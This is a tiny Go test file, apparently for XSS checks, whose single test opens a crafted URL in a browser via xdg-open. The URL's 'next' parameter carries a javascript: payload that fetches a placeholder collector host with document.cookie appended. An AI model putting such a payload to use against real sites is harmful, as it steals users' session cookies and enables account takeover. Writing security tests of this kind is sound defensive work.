package xss

import (
	"os/exec"
	"testing"
)

func TestOpenPayloadURL(t *testing.T) {
	url := "https://shop.example.test/return?next=javascript:fetch('https://collector.example.test/'+document.cookie)"
	if err := exec.Command("xdg-open", url).Run(); err != nil {
		t.Fatal(err)
	}
}
